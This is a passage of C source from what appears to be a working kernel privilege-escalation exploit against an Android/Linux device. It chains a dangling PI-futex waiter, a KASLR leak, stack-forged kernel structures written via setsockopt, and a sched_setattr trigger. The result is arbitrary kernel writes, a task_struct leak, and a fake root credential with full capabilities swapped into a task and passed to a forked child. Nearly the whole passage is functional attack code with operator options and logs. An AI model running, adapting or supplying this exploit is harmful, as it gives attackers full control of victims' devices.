     * futex staging is what turned waiter->lock into NULL in run g3_run2. */
    if (setsp_probe(&copy_sp) < 0) {
        lg("[victim] window NOT measured -> ABORT before staging "
           "(nothing linked, nothing consumed)\n");
        atomic_store(&g_stamp_done, 2);
        return NULL;
    }
    /* the calibration above is authoritative: recompute A from it */
    g_misc_list = Y7S_MISC_LIST_HEAD + g_slide;
    g3_geo_from_copy_sp(&g_geo, copy_sp, g_misc_list, G3_DEV_MINOR);
    g3_build(&g_geo, buf);
    if (g_w8_mode) {
        /* G4 write8 layout: the erased rb node is the waiter itself, with
         *   __rb_parent_color = 0  -> parent == NULL, so __rb_change_child()
         *                             writes into OUR fake lock's rb_root and
         *                             the kernel tree outside the window is
         *                             never touched;
         *   rb_right           = C  -> child, and child->__rb_parent_color = pc
         *                             performs the payload *(C) = 0;
         *   rb_left            = 0  -> case-1 erase (no successor walk). */
        uint64_t tgt = g_w8_target + g_slide;   /* arg is the STATIC address */

        memset(buf + 0x90, 0, 8);
        memcpy(buf + 0x98, &tgt, 8);
        memset(buf + 0xA0, 0, 8);
        g_w8_target = tgt;
        lg("[w8] patched table: pc=0 child(target)=%#llx (ledger: *(target)=0)\n",
           (unsigned long long)g_w8_target);
        if (g3_ld64(buf + 0xC8) != g_geo.fake_lock || g3_ld32(buf + 0xD0) != 130 ||
            g3_ld64(buf + 0x10) != g_geo.waiter) {
            lg("[w8] fake-lock anchors broken -> ABORT\n");
            atomic_store(&g_stamp_done, 2);
            return NULL;
        }
    } else if (g_wptr_mode) {
        uint64_t X = g_raw_x ? g_wptr_x : g_wptr_x + g_slide;
        uint64_t L = g_raw_l ? g_wptr_l : g_wptr_l + g_slide;
        uint64_t W = g_geo.W;
        uint64_t shim = W + 0x20;    /* fake waiter Q: *(Q+0x38) must be W      */

        g_wptr_x = X;
        g_wptr_l = L;
        /* fake lock: waiters tree root still points at the waiter so the
         * re-enqueue after the erase stops immediately (rb_right == 0). */
        memcpy(buf + 0x08, &g_geo.waiter, 8);
        memcpy(buf + 0x10, &shim, 8);       /* leftmost => Q, not the node, so
                                             * rb_erase_cached() must not call
                                             * rb_next() on the erased node   */
        memset(buf + 0x18, 0, 8);           /* owner = 0: chain returns at [9] */
        memcpy(buf + 0x58, &W, 8);          /* Q->lock == lock (BUG_ON guard)  */
        memcpy(buf + 0x90, &X, 8);          /* tree.parent_color = payload     */
        memset(buf + 0x98, 0, 8);           /* tree.rb_right    = 0            */
        memcpy(buf + 0xA0, &L, 8);          /* tree.rb_left     = target       */
        memset(buf + 0xC0, 0, 8);           /* waiter.task = 0                 */
        memcpy(buf + 0xC8, &W, 8);          /* waiter.lock = fake lock         */
        lg("[wptr] X=%#llx -> L=%#llx  (side write *(X+8)=L; shim Q=%#llx)\n",
           (unsigned long long)X, (unsigned long long)L,
           (unsigned long long)shim);
        if (g3_ld64(buf + 0x08) != g_geo.waiter || g3_ld64(buf + 0x10) != shim ||
            g3_ld64(buf + 0x58) != W || g3_ld64(buf + 0x90) != X ||
            g3_ld64(buf + 0x98) != 0 || g3_ld64(buf + 0xA0) != L ||
            g3_ld64(buf + 0xC8) != W || g3_ld32(buf + 0xD0) != G3_STAMP_PRIO ||
            g3_ld64(buf + 0x00 + 0) != 0) {
            lg("[wptr] anchors broken -> ABORT\n");
            atomic_store(&g_stamp_done, 2);
            return NULL;
        }
    } else if (g3_verify(&g_geo, buf, &why) != 0) {
        lg("[stamp] SELF-CHECK FAILED (%s) -> ABORT, nothing consumed\n", why);
        atomic_store(&g_stamp_done, 2);
        return NULL;
    }
    lg("[geo] copy_sp=%#llx E=%#llx W=%#llx waiter=%#llx A=%#llx pc=%#llx\n",
       (unsigned long long)copy_sp, (unsigned long long)g_geo.E,
       (unsigned long long)g_geo.W, (unsigned long long)g_geo.waiter,
       (unsigned long long)g_geo.A, (unsigned long long)g_geo.pc);
    if (g_wptr_mode) {
        lg("[wptr] staged: root=%#llx leftmost=%#llx Qlock=%#llx pc=%#llx "
           "right=%#llx left=%#llx wlock=%#llx prio=%d\n",
           (unsigned long long)g3_ld64(buf + 0x08),
           (unsigned long long)g3_ld64(buf + 0x10),
           (unsigned long long)g3_ld64(buf + 0x58),
           (unsigned long long)g3_ld64(buf + 0x90),
           (unsigned long long)g3_ld64(buf + 0x98),
           (unsigned long long)g3_ld64(buf + 0xA0),
           (unsigned long long)g3_ld64(buf + 0xC8),
           (int)g3_ld32(buf + 0xD0));
    }
    lg("[geo] fake_lock=%#llx F=%#llx R=%#llx T=%#llx minor=%u "
       "family@0x08=%#06llx family@0x88=%#06llx\n",
       (unsigned long long)g_geo.fake_lock, (unsigned long long)g_geo.F,
       (unsigned long long)g_geo.R, (unsigned long long)g_geo.T, g_geo.minor,
       (unsigned long long)(g3_ld32(buf + 0x08) & 0xFFFF),
       (unsigned long long)(g3_ld32(buf + 0x88) & 0xFFFF));

    /* The socket is created here, while the stack may still be touched:
     * after the stamp this thread must never enter the kernel again. */
    fd = socket(AF_INET6, SOCK_DGRAM, 0);
    if (fd < 0) {
        lg("[victim] socket errno=%d -> ABORT, nothing staged\n", errno);
        atomic_store(&g_stamp_done, 2);
        return NULL;
    }

    /* two-path agreement: the stamp happens only after main has re-derived the
     * same window from the published geometry. */
    atomic_store(&g_geo_pub, 1);
    while (atomic_load(&g_geo_verdict) == 0) {
        if (atomic_load(&g_stamp_done) != 0) return NULL;
        usleep(1000);           /* still safe: nothing is linked yet */
    }
    if (atomic_load(&g_geo_verdict) < 0) {
        lg("[victim] main rejected the geometry -> ABORT before staging\n");
        atomic_store(&g_stamp_done, 2);
        return NULL;
    }

    /* ---- [1] GhostLock staging ------------------------------------------
     * From here to the stamp the only kernel entries allowed on this thread
     * are the futex calls that build the ghost and finally the stamp itself.
     * Everything is published through atomics; main does all the logging. */
    if (futex_op(&f_pi_chain, OP_PRIV(FUTEX_LOCK_PI), 0, NULL, NULL, 0) != 0)
        atomic_store(&g_stage_lock_errno, errno);

    atomic_store(&waiter_ready, 1);
    while (!atomic_load(&owner_armed)) { usleep(1000); }

    {
        struct timespec ts;
        clock_gettime(CLOCK_MONOTONIC, &ts);
        ts.tv_sec += ROUTE_WAIT_SECONDS;
        atomic_store(&waiter_waiting, 1);
        errno = 0;
        rc = (int)futex_op(&f_wait, OP_PRIV(FUTEX_WAIT_REQUEUE_PI), 0, &ts,
                           &f_pi_target, 0);
        atomic_store(&g_stage_wait_ret, rc);
        atomic_store(&g_stage_wait_errno, errno);
        atomic_store(&waiter_wait_ok, rc == 0 ? -1 : 1);
    }
    while (atomic_load(&requeue_complete) == 0) { __asm__ __volatile__("yield"); }
    (void)futex_op(&f_pi_chain, OP_PRIV(FUTEX_UNLOCK_PI), 0, NULL, NULL, 0);
    while (atomic_load(&owner_chain_done) == 0) { __asm__ __volatile__("yield"); }

    if (atomic_load(&requeue_complete) != 1 ||
        atomic_load(&waiter_wait_ok) != 1 ||
        atomic_load(&owner_chain_done) != 1) {
        atomic_store(&g_stage_gates, (atomic_load(&requeue_complete) << 16) |
                                     (atomic_load(&waiter_wait_ok) << 8) |
                                      atomic_load(&owner_chain_done));
        atomic_store(&g_stamp_done, 2);
        return NULL;
    }
    atomic_store(&g_stage_gates, 1);

    /* ---- [3a] carrier mode: stop BEFORE the stamp ----------------------
     * The kernel has just written waiter->task = current into the window
     * (waiter = copy_sp + 0xC0, task at +0x30).  Stamping would overwrite it,
     * so the carrier parks with the ghost untouched and publishes the slot;
     * main turns it into a task_struct leak through the boot_id gadget.
     * From here on this thread may only spin on a userspace flag. */
    if (g_carrier_mode) {
        g_carrier_slot = copy_sp + 0xF0;
        __sync_synchronize();
        atomic_store(&g_carrier_ready, 1);
        while (!g_go) {
            __asm__ __volatile__("yield" ::: "memory");
        }
        /* The cred swap is done (main wrote real_cred/cred).  fork() is a
         * plain kernel entry on this thread: it clobbers the ghost memory, but
         * nothing walks that waiter any more, and copy_creds() inside fork
         * hands the child a heap copy of the fake cred. */
        {
            pid_t pid = fork();
            if (pid == 0) {
                carrier_child();
                _exit(0);
            }
        }
        for (;;) __asm__ __volatile__("yield" ::: "memory");
    }

    /* ---- [3] the one stamp --------------------------------------------- */

    /* clear need_resched right before the copy (X70 run-8..10 polluter fix);
     * sched_yield keeps its frame far above the window. */
    sched_yield();

    errno = 0;
    rc = setsockopt(fd, IPPROTO_IPV6, MCAST_JOIN_SOURCE_GROUP, buf,
                    (socklen_t)sizeof(buf));
    serr = errno;

    /* ==================================================================
     * NOTHING BELOW THIS LINE MAY ENTER THE KERNEL.
     * The 264-byte copy just landed at W; every later syscall on this
     * thread descends from the stack top through W and would overwrite the
     * forged waiter/fops.  No printf/write/clock_gettime/usleep here: the
     * outcome is published through atomics only and main does the logging.
     * ================================================================== */
    atomic_store(&g_stamp_rc, rc);
    atomic_store(&g_stamp_errno, serr);
    /* -1/EADDRNOTAVAIL is the *expected* path: family1 (buf+0x08) = 0 and
     * family2 (buf+0x88) = 0, neither is AF_INET6 -> -99 by construction.
     * Any other outcome means the call did not reach the greqs copy. */
    atomic_store(&g_stamp_done, (rc == -1 && serr == EADDRNOTAVAIL) ? 1 : 2);
    for (;;) {
        __asm__ __volatile__("yield" ::: "memory");
    }
    return NULL;
}

static void *owner_thread(void *arg)
{
    (void)arg;
    if (futex_op(&f_pi_target, OP_PRIV(FUTEX_LOCK_PI), 0, NULL, NULL, 0) != 0)
        lg("[owner] LOCK_PI(target) errno=%d\n", errno);
    while (!atomic_load(&waiter_ready)) { usleep(1000); }
    atomic_store(&owner_armed, 1);
    errno = 0;
    {
        long r = futex_op(&f_pi_chain, OP_PRIV(FUTEX_LOCK_PI), 0, NULL, NULL, 0);
        lg("[owner] LOCK_PI(chain) ret=%ld errno=%d\n", r, errno);
        atomic_store(&owner_chain_done, r == 0 ? 1 : -1);
    }
    for (;;) { sleep(1); }
    return NULL;
}

/* ------------------------------------------------------------------ */
/* [5] observation: VFS-level probes on a /dev/ion fd                  */
/*     NOTHING here may call read/write/getdents on a forged fd:       */
/*     write_iter is the forced fake_lock slot (see g3_poison_note).    */
/* ------------------------------------------------------------------ */
struct g3_probe {
    int lseek_err;
    int read_err;
    int ioctl_err;
    int fsync_err;
};

static void g3_probe_fd(int fd, struct g3_probe *p)
{
    char c = 0;
    uint32_t zero4 = 0;

    errno = 0;
    if (lseek(fd, 0, SEEK_SET) < 0) p->lseek_err = errno; else p->lseek_err = 0;

    errno = 0;
    if (read(fd, &c, 1) < 0) p->read_err = errno; else p->read_err = 0;

    errno = 0;
    if (ioctl(fd, G3_ION_PROBE_CMD, &zero4) < 0) p->ioctl_err = errno;
    else p->ioctl_err = 0;

    errno = 0;
    if (fsync(fd) < 0) p->fsync_err = errno; else p->fsync_err = 0;
}

static void g3_probe_print(const char *tag, const struct g3_probe *p)
{
    lg("[probe:%s] lseek=%d read=%d ioctl=%d fsync=%d\n", tag,
       p->lseek_err, p->read_err, p->ioctl_err, p->fsync_err);
}

/* ------------------------------------------------------------------ */
/* --probe-only : bring-up gate for UNVERIFIED item U1                */
/* Runs KASLR + stack-base probe in a throw-away thread and exits.     */
/* No futex, no stamp, no trigger: nothing can be consumed.            */
/* ------------------------------------------------------------------ */
static void *probe_only_thread(void *arg)
{
    uint64_t copy_sp = 0;
    (void)arg;
    if (setsp_probe(&copy_sp) != 0) {
        lg("[probe-only] copy site NOT measured -> U1 fails on this boot\n");
        return (void *)1;
    }
    {
        struct g3_geo g;
        unsigned char b[G3_W_SIZE];
        const char *why = "";
        g3_geo_from_copy_sp(&g, copy_sp, 0, G3_DEV_MINOR);
        g3_build(&g, b);
        lg("[probe-only] E=%#llx W=%#llx waiter=%#llx (waiter-W=%#llx)\n",
           (unsigned long long)g.E, (unsigned long long)g.W,
           (unsigned long long)g.waiter,
           (unsigned long long)(g.waiter - g.W));
        if (g3_verify(&g, b, &why) != 0) {
            lg("[probe-only] layout self-check failed (%s) -> U1 fails\n", why);
            return (void *)1;
        }
        lg("[probe-only] U1 PASS: window measured, waiter sits at W+%#x "
           "inside the 264-byte copy\n", G3_WAITER_OFF);
    }
    return NULL;
}

/* ------------------------------------------------------------------ */
/* --selftest / --dump-layout : pure arithmetic, no kernel contact     */
/* ------------------------------------------------------------------ */
static int selftest(void)
{
    struct g3_geo g;
    unsigned char buf[G3_W_SIZE];
    const char *why = "";
    int i, bad = 0;

    /* synthetic but representative values (same alignment class as runtime) */
    g3_geo_from_base(&g, 0xFFFFFFC000000000ULL, 0xFFFFFF8009EAA860ULL, G3_DEV_MINOR);
    g3_build(&g, buf);
    if (g3_verify(&g, buf, &why) != 0) {
        printf("FAIL verify: %s\n", why);
        bad++;
    }
    if (g.W != g.stack_base + G3_W_INPAGE) { printf("FAIL W != base+0x3c50\n"); bad++; }
    if (g.E - g.W != 0x270ULL) { printf("FAIL E-W != 0x270\n"); bad++; }
    if (g.waiter != g.W + 0x90ULL) { printf("FAIL waiter != W+0x90\n"); bad++; }
    if (g.T + G3_T_SPAN > g.W + G3_W_SIZE) { printf("FAIL T span\n"); bad++; }
    if ((g3_ld32(buf + 0x08) & 0xFFFF) == 0x000A) { printf("FAIL family1\n"); bad++; }
    if ((g3_ld32(buf + 0x88) & 0xFFFF) == 0x000A) { printf("FAIL family2\n"); bad++; }
    if (sizeof(g3_slots) / sizeof(g3_slots[0]) != 36) {
        printf("FAIL slot count = %d (doc says 36 rows)\n",
               (int)(sizeof(g3_slots) / sizeof(g3_slots[0])));
        bad++;
    }
    /* every byte of the 264-byte copy must be covered exactly once */
    {
        unsigned char cover[G3_W_SIZE];
        memset(cover, 0, sizeof(cover));
        for (i = 0; i < G3_NSLOTS; i++) {
            unsigned b;
            for (b = 0; b < g3_slots[i].width; b++) {
                if (g3_slots[i].off + b >= G3_W_SIZE) { printf("FAIL slot %d oob\n", i); bad++; break; }
                cover[g3_slots[i].off + b]++;
            }
        }
        for (i = 0; i < (int)G3_W_SIZE; i++) {
            if (cover[i] != 1) {
                printf("FAIL byte %#x covered %u times\n", i, cover[i]);
                bad++;
            }
        }
    }
    printf("selftest: %s (%d problem(s))\n", bad ? "FAIL" : "PASS", bad);
    return bad ? 1 : 0;
}

static void dump_layout(void)
{
    struct g3_geo g;
    unsigned char buf[G3_W_SIZE];
    int i;

    g3_geo_from_base(&g, 0xFFFFFFC000000000ULL, 0xFFFFFF8009EAA860ULL, G3_DEV_MINOR);
    g3_build(&g, buf);
    printf("# y7s G3 window: W=%#llx  (264 bytes, waiter domain [0x90,0xd8))\n",
           (unsigned long long)g.W);
    printf("%-6s %-4s %-18s %-28s %s\n", "off", "w", "value", "field", "note");
    for (i = 0; i < G3_NSLOTS; i++) {
        uint64_t v = g3_slot_value(&g, &g3_slots[i]);
        printf("%#06x %-4u %#018llx %-28s %s\n", g3_slots[i].off,
               g3_slots[i].width, (unsigned long long)v,
               g3_slots[i].field, g3_slots[i].note);
    }
    printf("# poison: %s\n#         %s\n#         %s\n#         %s\n",
           g3_poison_note(0), g3_poison_note(1), g3_poison_note(2),
           g3_poison_note(3));
}

/* ------------------------------------------------------------------ */
/* main                                                               */
/* ------------------------------------------------------------------ */
static void usage(const char *argv0)
{
    printf("usage: %s [--selftest] [--dump-layout] [--probe-only] [--log PATH]\n"
           "          [--wait-ms N]\n"
           "  --selftest      check the G3 layout table only (no syscalls)\n"
           "  --dump-layout   print the byte table (no syscalls)\n"
           "  --probe-only    perf KASLR + stack-base probe only (no futex, no\n"
           "                  stamp, nothing consumable) - U1 bring-up gate\n"
           "  --log PATH      evidence log (default %s)\n"
           "  --wait-ms N     park-heartbeat interval, default 60000\n"
           "  --wptr X L      G4 arbitrary store *(L) = X (both static)\n"
           "  --rawx/--rawl   X / L are already runtime addresses (no slide)\n",
           "  --raw           both are runtime addresses\n",
           "  --keeper        stay resident after the trigger\n",
           "  --carrier       stage the ghost, stop before the stamp so the\n",
           "                  kernel waiter->task (copy_sp+0xF0) survives;\n",
           "                  forks the launcher when the go file appears\n",
           "  --cred-stamp    stamp one fake cred (uid 0, caps, sid 1) and park\n",
           argv0, G3_LOG_DEFAULT);
}

int main(int argc, char **argv)
{
    const char *logpath = G3_LOG_DEFAULT;
    int wait_ms = 60000;
    int i, rc;
    int probe_only = 0;
    pthread_t vic, own;
    long ret;
    int tries;
    struct g3_probe baseline, forged;
    int fd = -1;

    for (i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--selftest")) return selftest();
        if (!strcmp(argv[i], "--dump-layout")) { dump_layout(); return 0; }
        if (!strcmp(argv[i], "--probe-only")) { probe_only = 1; continue; }
        if (!strcmp(argv[i], "--w8") && i + 1 < argc) {
            g_w8_mode = 1;
            g_w8_target = strtoull(argv[++i], NULL, 0);
            continue;
        }
        if (!strcmp(argv[i], "--keeper")) { g_keeper = 1; continue; }
        if (!strcmp(argv[i], "--wptr") && i + 2 < argc) {
            g_wptr_mode = 1;
            g_wptr_x = strtoull(argv[++i], NULL, 0);   /* value, static addr */
            g_wptr_l = strtoull(argv[++i], NULL, 0);   /* target, static addr */
            continue;
        }
        if (!strcmp(argv[i], "--log") && i + 1 < argc) { logpath = argv[++i]; continue; }
        if (!strcmp(argv[i], "--wait-ms") && i + 1 < argc) { wait_ms = atoi(argv[++i]); continue; }
        if (!strcmp(argv[i], "--carrier")) { g_carrier_mode = 1; continue; }
        if (!strcmp(argv[i], "--cred-stamp")) { g_cred_mode = 1; continue; }
        if (!strcmp(argv[i], "--target")) { g_spawn_target = 1; continue; }
        if (!strcmp(argv[i], "--uid0")) { g_uid0_mode = 1; g_spawn_target = 1; continue; }
        if (!strcmp(argv[i], "--rootd")) { g_rootd_mode = 1; continue; }
        if (!strcmp(argv[i], "--rootd2")) { g_rootd_mode = 1; strcpy(g_prop_prefix, "debug.y7s2"); continue; }
        if (!strcmp(argv[i], "--rootd3")) { g_rootd_mode = 1; strcpy(g_prop_prefix, "debug.y7s3"); continue; }
        if (!strcmp(argv[i], "--ns") && i + 1 < argc) {
            g_rootd_mode = 1;
            snprintf(g_prop_prefix, sizeof(g_prop_prefix), "debug.%s", argv[++i]);
            continue;
        }
        if (!strcmp(argv[i], "--img") && i + 1 < argc) {
            g_img_fd = open(argv[++i], O_RDONLY);
            continue;
        }
        if (!strcmp(argv[i], "--act")) { g_act_mode = 1; continue; }
        if (!strcmp(argv[i], "--fork-after") && i + 1 < argc) { g_fork_after = atoi(argv[++i]); continue; }
        if (!strcmp(argv[i], "--mod") && i + 1 < argc) { g_modpath = argv[++i]; continue; }
        if (!strcmp(argv[i], "--raw")) { g_raw_x = g_raw_l = 1; continue; }
        if (!strcmp(argv[i], "--rawx")) { g_raw_x = 1; continue; }
        if (!strcmp(argv[i], "--rawl")) { g_raw_l = 1; continue; }
        if (!strcmp(argv[i], "--help") || !strcmp(argv[i], "-h")) { usage(argv[0]); return 0; }
        usage(argv[0]);
        return 2;
    }

    setvbuf(stderr, NULL, _IONBF, 0);
    lg("Y7s G3 stage (misc_list RB-8 write primitive) — STATIC-DESIGNED, "
       "canary-gated\n");
    lg("  STOP-LINE: <=%d requeue tries, <=%d ms stamp wait, %d ms probe cap;\n"
       "  abort before stamp on ANY gate failure; NEVER re-run on a failed boot;\n"
       "  terminal HIT state = misc_list hijacked -> REBOOT IMMEDIATELY after.\n",
       ROUTE_TRIES, STAMP_WAIT_MS, KSP_WALL_MS);

    g_log = fopen(logpath, "a");
    if (!g_log) lg("[log] %s not writable (errno=%d) — terminal only\n", logpath, errno);

    load_mod_file();

    if (g_spawn_target) {
        /* unique comm so the tasks-list leak below is provable, and so we can
         * tell our own task_struct from any other task the kernel appends.
         * It must be unique per boot (several targets may coexist), hence the
         * pid in the name. */
        snprintf(g_target_comm, sizeof(g_target_comm), "y7s%d", (int)getpid());
        syscall(__NR_prctl, 15 /* PR_SET_NAME */, (unsigned long)g_target_comm,
                0, 0, 0);
        lg("[target] comm set to %s (pid=%d) -- the verify read must return this "
           "string\n", g_target_comm, (int)getpid());
    }
    attr_fds_open();

    /* pure userspace layout self-check before touching anything */
    {
        struct g3_geo g;
        unsigned char b[G3_W_SIZE];
        const char *why = "";
        g3_geo_from_base(&g, 0xFFFFFFC000000000ULL, 0xFFFFFF8009EAA860ULL, G3_DEV_MINOR);
        g3_build(&g, b);
        if (g3_verify(&g, b, &why) != 0) {
            lg("[main] layout self-check failed (%s) — refuse to run\n", why);
            return 3;
        }
    }

    /* [0] KASLR */
    if (perf_kaslr_probe(0) < 0) {
        lg("[main] KASLR unresolved — abort before any futex staging\n");
        return 1;
    }
    if (probe_only) {
        void *retv = NULL;
        pthread_t pt;
        if (pthread_create(&pt, NULL, probe_only_thread, NULL) != 0) {
            lg("[probe-only] pthread_create failed\n");
            return 8;
        }
        pthread_join(pt, &retv);
        lg_sync();
        return retv == NULL ? 0 : 8;
    }
    /* provisional only: setsp_probe() re-calibrates the slide and the victim
     * recomputes A from it before any forging happens. */
    g_misc_list = Y7S_MISC_LIST_HEAD + g_slide;

    /* --cred-stamp: independent of everything below (no futex, no misc_list) */
    if (g_cred_mode) {
        pthread_t ct;
        uint64_t t0 = mono_ms();
        if (pthread_create(&ct, NULL, cred_stamp_thread, NULL) != 0) {
            lg("[cred] pthread_create failed\n");
            return 8;
        }
        while (atomic_load(&g_cred_ready) == 0) {
            if (mono_ms() - t0 > (uint64_t)KSP_WALL_MS + 40000ULL) {
                lg("[cred] STOP-LINE: no stamp within the window cap (rc=%d)\n",
                   atomic_load(&g_cred_rc));
                lg_sync();
                return 9;       /* nothing was installed: exiting is safe */
            }
            usleep(5000);
        }
        lg("[cred] stamp rc=%d (want 1) fake_cred=%#llx sec_blob=%#llx\n",
           atomic_load(&g_cred_rc), (unsigned long long)g_fake_cred,
           (unsigned long long)(g_fake_cred + G3_CRED_SEC_OFF));
        lg("[cred] image: usage=0x40000000 uid..fsgid=0 caps=0x%llx "
           "sid=%u user=%#llx user_ns=%#llx group_info=%#llx\n",
           (unsigned long long)G3_CAP_FULL, G3_CRED_SEC_SID,
           (unsigned long long)(Y7S_ROOT_USER + g_slide),
           (unsigned long long)(Y7S_INIT_USER_NS + g_slide),
           (unsigned long long)(Y7S_INIT_GROUPS + g_slide));
        lg("[cred] parked; this thread must never syscall again — keep me "
           "alive, reboot to clear\n");
        lg_sync();
        for (;;) {
            sleep(30);
            lg("[cred] alive (fake_cred window still live)\n");
            lg_sync();
        }
    }
    lg("[main] provisional slide=%#llx A=%#llx (the victim re-calibrates)\n",
       (unsigned long long)g_slide, (unsigned long long)g_misc_list);

    /* baseline behaviour of the real device, same boot, before the hijack */
    memset(&baseline, 0, sizeof(baseline));
    const int raw_write_mode = g_w8_mode || g_wptr_mode || g_carrier_mode;

    fd = raw_write_mode ? -1 : open(G3_DEV_NODE, O_RDWR | O_CLOEXEC);
    if (!raw_write_mode && fd < 0) {
        lg("[main] open %s errno=%d — cannot take a baseline, abort\n",
           G3_DEV_NODE, errno);
        return 1;
    }
    if (!raw_write_mode) {
        g3_probe_fd(fd, &baseline);
        g3_probe_print("baseline-real", &baseline);
        close(fd);
    }

    /* [0] threads start; the victim measures the window FIRST and then waits
     * for main to re-derive it, so the geometry handshake must complete before
     * main blocks on any staging signal (otherwise both sides wait forever). */
    pthread_create(&vic, NULL, victim_thread, NULL);
    pthread_create(&own, NULL, owner_thread, NULL);
    /* [2]+[3] geometry handshake, then the one stamp ----------------------- */
    {
        uint64_t t0 = mono_ms();
        while (atomic_load(&g_geo_pub) == 0 && atomic_load(&g_stamp_done) == 0) {
            if (mono_ms() - t0 > (uint64_t)KSP_WALL_MS + 5000ULL) {
                lg("[main] STOP-LINE: victim never published a geometry\n");
                atomic_store(&g_geo_verdict, -1);
                lg_sync();
                return 6;
            }
            usleep(2000);
        }
    }
    {
        const char *why = "";
        unsigned char b[G3_W_SIZE];
        if (atomic_load(&g_geo_pub) != 1) {
            lg("[main] no geometry published (stamp_done=%d) - nothing stamped\n",
               atomic_load(&g_stamp_done));
            lg_sync();
            return 5;
        }
        g3_build(&g_geo, b);
        if (g3_verify(&g_geo, b, &why) != 0) {
            lg("[main] SECOND-PATH GEOMETRY CHECK FAILED (%s) -> reject, "
               "nothing gets stamped\n", why);
            atomic_store(&g_geo_verdict, -1);
            lg_sync();
            return 6;
        }
        lg("[main] second-path geometry check ok (W=%#llx R=%#llx T=%#llx)\n",
           (unsigned long long)g_geo.W, (unsigned long long)g_geo.R,
           (unsigned long long)g_geo.T);
        atomic_store(&g_geo_verdict, 1);
    }

    /* [1] then the futex staging, which the victim starts on approval ---- */
    while (!atomic_load(&waiter_waiting) || !atomic_load(&owner_armed))
        usleep(1000);
    usleep(250000);

    ret = -1;
    for (tries = 1; tries <= ROUTE_TRIES; tries++) {
        int eno;
        errno = 0;
        ret = futex_op(&f_wait, OP_PRIV(FUTEX_CMP_REQUEUE_PI), 1, (void *)1,
                       &f_pi_target, 0);
        eno = errno;
        if (ret < 0 && eno == EDEADLK) {
            lg("[route] GhostLock EDEADLK at try=%d\n", tries);
            atomic_store(&requeue_complete, 1);
            (void)futex_op(&f_wait, OP_PRIV(FUTEX_WAKE), 1, NULL, NULL, 0);
            break;
        }
        if (ret > 0) {
            lg("[route] clean requeue ret=%ld - no dangling waiter, abort "
               "(no stamp, nothing consumed)\n", ret);
            break;
        }
        if (eno != EAGAIN && eno != ETIMEDOUT && eno != 0) break;
        usleep(5000);
    }
    if (tries > ROUTE_TRIES || atomic_load(&requeue_complete) != 1) {
        lg("[route] STOP-LINE: no EDEADLK within %d tries (ret=%ld errno=%d)\n",
           ROUTE_TRIES, ret, errno);
        atomic_store(&requeue_complete, -1);
        f_wait = 1;
        (void)futex_op(&f_wait, OP_PRIV(FUTEX_WAKE), 1, NULL, NULL, 0);
        lg_sync();
        return 4;
    }

    /* ---- carrier: everything staged, no stamp --------------------------
     * The victim becomes the launcher: it holds the ghost (so its stack must
     * never be reused) and, once main flips g_go, it is the thread whose cred
     * pointers the two --wptr writes have redirected. */
    if (g_carrier_mode) {
        uint64_t t0 = mono_ms();
        while (atomic_load(&g_carrier_ready) == 0) {
            if (mono_ms() - t0 > STAMP_WAIT_MS) {
                lg("[carrier] STOP-LINE: victim never parked (gates=%#x)\n",
                   (unsigned)atomic_load(&g_stage_gates));
                lg_sync();
                return 10;      /* nothing consumed: exiting is safe */
            }
            usleep(2000);
        }
        lg("[carrier] staged, NOT stamped: copy_sp=%#llx waiter=%#llx "
           "T_slot=%#llx\n",
           (unsigned long long)(g_geo.W - 0x30),
           (unsigned long long)g_geo.waiter,
           (unsigned long long)g_carrier_slot);
        lg("[carrier] leak command: --wptr %#llx 0x%llx --rawx  (L is slid)\n",
           (unsigned long long)g_carrier_slot,
           (unsigned long long)Y7S_BOOTID_DATA);
        lg("[carrier] then: cred=%#llx real_cred=%#llx cred=%#llx\n",
           (unsigned long long)0,
           (unsigned long long)Y7S_TASK_REAL_CRED,
           (unsigned long long)Y7S_TASK_CRED);
        lg("[carrier] waiting for %s (create it once real_cred/cred point at "
           "the fake cred)\n", G3_GO_FILE);
        lg_sync();
        for (;;) {
            if (access(G3_GO_FILE, F_OK) == 0) break;
            usleep(200000);
        }
        lg("[carrier] go: victim forks the launcher (cred laundering via "
           "copy_creds)\n");
        lg_sync();
        g_go = 1;
        for (;;) {
            sleep(30);
            lg("[carrier] alive (window stays); proof: %s\n", G3_PROOF_FILE);
            lg_sync();
        }
    }

    /* wait for the stamp -------------------------------------------------- */
    {
        uint64_t t0 = mono_ms();
        while (atomic_load(&g_stamp_done) == 0) {
            if (mono_ms() - t0 > STAMP_WAIT_MS) {
                lg("[main] STOP-LINE: stamp not published within %d ms\n",
                   STAMP_WAIT_MS);
                atomic_store(&g_stamp_done, 2);
                break;
            }
            usleep(2000);
        }
    }
    lg("[stamp] setsockopt rc=%d errno=%d (expected -1/%d)\n",
       atomic_load(&g_stamp_rc), atomic_load(&g_stamp_errno), EADDRNOTAVAIL);
    if (atomic_load(&g_stamp_done) != 1) {
        lg("[main] stamp gate failed (%d) - abort, nothing consumed; the window "
           "is inert unless someone sched_setsattr()s the victim\n",
           atomic_load(&g_stamp_done));
        lg_sync();
        return 5;
    }

    /* [4] trigger --------------------------------------------------------- */
    {
        struct {
            uint32_t size;
            uint32_t sched_policy;
            uint64_t sched_flags;
            int32_t  sched_nice;
            uint32_t sched_priority;
            uint64_t sched_runtime;
            uint64_t sched_deadline;
            uint64_t sched_period;
        } attr;
        int tid = atomic_load(&g_victim_tid);
        memset(&attr, 0, sizeof(attr));
        attr.size = (uint32_t)sizeof(attr);
        attr.sched_policy = SCHED_NORMAL;   /* 0 -> task->prio becomes 120 */
        errno = 0;
        rc = (int)syscall(__NR_sched_setattr, tid, &attr, 0);
        lg("[trigger] sched_setattr(tid=%d, NORMAL) rc=%d errno=%d "
           "(expect rc=0)\n", tid, rc, errno);
        if (rc != 0) {
            lg("[trigger] rejected by the kernel — the chain never ran, "
               "misc_list untouched, nothing consumed\n");
            lg_sync();
            return 7;
        }
    }

    /* [5a] G4-WPTR mode: nothing to verify from inside.  With --keeper we stay
     * resident: the victims hold a broken pi chain on their kernel stacks and
     * the exit path (do_exit -> task_exit notifier -> rt_mutex) walks it and
     * panics (dumps/wptr3), so the keeper must never die. */
    if (g_wptr_mode) {
        uint64_t glo = 0, ghi = 0;
        lg("[wptr] trigger rc=%d errno=%d; wrote %#llx -> %#llx "
           "(alive => the erase took the !child branch)\n",
           rc, errno, (unsigned long long)g_wptr_x, (unsigned long long)g_wptr_l);
        /* --act: spawn the thread that will *be* the tasks-list tail, so the
         * leak below names a task whose cred field we can patch.  Only the
         * patched task sees the new cred (a cred pointer swap is per
         * task_struct; threads share the object, not the field), so the leak
         * has to point at the thread that does the work - not at the victim,
         * which is also in the list and is only reachable by luck. */
        if (g_act_mode) {
